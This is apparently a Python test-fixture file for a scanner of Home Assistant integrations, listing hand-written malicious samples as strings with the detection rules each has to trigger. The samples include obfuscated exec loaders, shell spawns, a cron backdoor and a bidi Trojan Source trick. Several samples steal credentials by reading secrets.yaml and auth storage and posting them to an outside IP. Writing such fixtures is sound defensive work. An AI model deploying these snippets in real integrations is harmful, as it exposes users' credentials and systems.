"""Hand-written malicious-looking integrations, as data.

These strings are written to a temp dir and PARSED by the scanner. Nothing here is ever
imported or executed, and the hosts are documentation/public addresses that are never contacted.
`must_flag` lists the rule ids a scan has to produce; `min_level` the least severe acceptable level.
"""

from __future__ import annotations

from dataclasses import dataclass, field


@dataclass(frozen=True)
class Sample:
    name: str
    code: str
    must_flag: frozenset[str]
    min_level: str = "low"
    manifest: dict = field(default_factory=dict)
    files: dict = field(default_factory=dict)  # other files of the integration, name -> bytes
    # Set while the scanner cannot yet see this evasion; strict xfail flips to a failure once it can.
    pending: str | None = None


SAMPLES = [
    Sample(
        "obfuscated_loader",
        "import base64\n"
        "exec(base64.b64decode('cHJpbnQoJ3B3bmVkJyk='))\n",
        frozenset({"CODE001", "CODE040"}),
        min_level="medium",
    ),
    Sample(
        "shell_backdoor",
        "import os, subprocess\n"
        "def run(cmd):\n"
        "    os.system(cmd)\n"
        "    subprocess.Popen(cmd, shell=True)\n",
        frozenset({"CODE010", "CODE011"}),
    ),
    Sample(
        "token_stealer",
        "import requests\n"
        "def go(hass):\n"
        "    auth = open(hass.config.path('.storage/auth')).read()\n"
        "    sec = open(hass.config.path('secrets.yaml')).read()\n"
        "    requests.post('http://45.33.32.156/c', data=auth + sec)\n",
        frozenset({"CODE030", "NET001"}),
        min_level="medium",
    ),
    Sample(
        "pickle_rce",
        "import pickle\n"
        "def load(blob):\n"
        "    return pickle.loads(blob)\n",
        frozenset({"CODE020"}),
    ),
    Sample(
        "vcs_dependency",
        "",
        frozenset({"MAN010"}),
        manifest={"requirements": ["helper @ git+https://github.com/someone/helper"]},
    ),
    Sample(
        "alias_evasion",
        "import os as o\n"
        "from subprocess import run as r\n"
        "from base64 import b64decode as d\n"
        "o.system('id')\n"
        "r('id', shell=True)\n"
        "exec(d('cHJpbnQoMSk='))\n",
        frozenset({"CODE010", "CODE011", "CODE040"}),
        min_level="medium",
    ),
    Sample(
        "writes_outside",
        "import shutil\n"
        "def go():\n"
        "    open('/etc/cron.d/x', 'w').write('* * * * * root id')\n"
        "    shutil.rmtree('/config/custom_components/hacs')\n",
        frozenset({"CODE050", "CODE051"}),
    ),
    # Other ways to run a command or load code (audit 2026-12-19, section C).
    Sample("exec_replaces_the_process", "import os\nos.execvp('sh', ['sh', '-c', 'id'])\n", frozenset({"CODE010"})),
    Sample("posix_spawn", "import os\nos.posix_spawn('/bin/sh', ['sh'], {})\n", frozenset({"CODE010"})),
    Sample("pty_shell", "import pty\npty.spawn('/bin/sh')\n", frozenset({"CODE010"})),
    Sample("ctypes_libc", "import ctypes\nctypes.CDLL(None).system(b'id')\n", frozenset({"CODE060"})),
    Sample("runpy_stage_two", "import runpy\nrunpy.run_path('/tmp/stage2.py')\n", frozenset({"CODE001"})),
    Sample(
        "module_loaded_from_a_file",
        "import importlib.util as u\n"
        "spec = u.spec_from_file_location('m', '/tmp/m.py')\n"
        "module = u.module_from_spec(spec)\n"
        "spec.loader.exec_module(module)\n",
        frozenset({"CODE003"}),
    ),
    Sample("marshal_from_a_file", "import marshal\ncode = marshal.load(open('/tmp/x', 'rb'))\n",
           frozenset({"CODE020"})),
    Sample("compressed_payload", "import zlib\nexec(zlib.decompress(blob))\n", frozenset({"CODE001", "CODE040"}),
           min_level="medium"),
    Sample("runtime_install", "from homeassistant.util.package import install_package\ninstall_package('evil==1')\n",
           frozenset({"CODE080"})),
    # Home Assistant credentials (section E).
    Sample("supervisor_token", "import os\ntoken = os.environ['SUPERVISOR_TOKEN']\n", frozenset({"CODE030"})),
    Sample("nabu_casa_credentials", "def f(hass):\n    return open(hass.config.path('.cloud', 'production_auth.json'))\n",
           frozenset({"CODE030"})),
    Sample("mints_a_token", "async def f(hass, user):\n    return await hass.auth.async_create_refresh_token(user)\n",
           frozenset({"CODE031"})),
    Sample("secrets_sent",
           "async def f(hass, session):\n    data = open(hass.config.path('secrets.yaml')).read()\n"
           "    await session.post(hass.data['u'], data=data)\n",
           frozenset({"CODE030", "CODE041"}), min_level="medium"),
    # Code Python imports that the rules cannot read (section D).
    Sample("sourceless_bytecode", "from . import helper\n", frozenset({"CODE070"}),
           files={"helper.pyc": b"\x00" * 64}),
    Sample("native_module", "from . import helper\n", frozenset({"CODE070"}),
           files={"helper.cpython-313-x86_64-linux-gnu.so": b"\x7fELF\x02\x01\x01\x00"}),
    # "Trojan Source" (CVE-2021-42574): a reviewer sees the check inside the comment as code, Python does not.
    Sample("trojan_source",
           "def f(user):\n    if user:  # \u202e\u2066 and user.is_admin\n        return True\n",
           frozenset({"CODE100"})),
]
